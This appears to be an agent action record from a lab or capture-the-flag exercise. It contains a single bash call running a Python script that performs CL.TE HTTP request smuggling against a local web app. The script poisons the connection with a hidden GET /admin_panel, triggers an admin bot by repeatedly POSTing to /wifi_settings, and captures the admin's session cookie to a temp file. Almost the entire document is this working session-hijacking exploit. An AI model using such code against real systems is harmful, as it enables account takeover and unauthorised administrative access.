# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\n# Trigger admin bot: POST /wifi_settings (settings change may notify admin) while poisoned conn listens. Also poison /login.\nimport socket,time,re,threading\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\nstop=False\nfound=[]\ndef listener():\n    while not stop:\n        try:\n            s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n            # smuggle GET /admin_panel with our cookie, Connection keep-alive, then poll GET / on same conn\n            inner='GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session='+COOKIE+'\\r\\nConnection: keep-alive\\r\\n\\r\\n'\n            body=('0\\r\\n\\r\\n'+inner).encode()\n            data=(f'POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n            s.sendall(data)\n            time.sleep(0.5)\n            s.sendall(b'GET /dashboard HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session='+COOKIE.encode()+b'\\r\\n\\r\\n')\n            s.settimeout(6); buf=b''\n            try:\n                while True:\n                    c=s.recv(4096)\n                    if not c: break\n                    buf+=c\n            except socket.timeout: pass\n            s.close()\n            n=len([m for m in re.finditer(rb'HTTP/1\\.1 \\d{3}', buf)])\n            for m in re.finditer(rb'Set-Cookie: session=([^;\\r\\n]+)', buf):\n                if m.group(1)!=COOKIE.encode():\n                    found.append((n,m.group(1)))\n                    open('/tmp/hrs_admin_stolen.bin','wb').write(buf)\n                    return\n            time.sleep(0.5)\n        except Exception as e:\n            time.sleep(1)\nt=threading.Thread(target=listener,daemon=True); t.start()\n# trigger admin bot activity: repeatedly login/logout and wifi POST\nfor i in range(6):\n    subprocess=None\n    import subprocess as sp\n    sp.run(['curl','-s','-b','/tmp/hrs_cookies2.txt','-X','POST','http://127.0.0.1:32862/wifi_settings','-d','ssid=router\u0026password=secret123','--data-urlencode','security=WPA/WPA2 Personal','-o','/dev/null'])\n    time.sleep(5)\nstop=True\nprint('found:',found)\nEOF"},"identifier":"trigger_admin_bot_listen"}
```

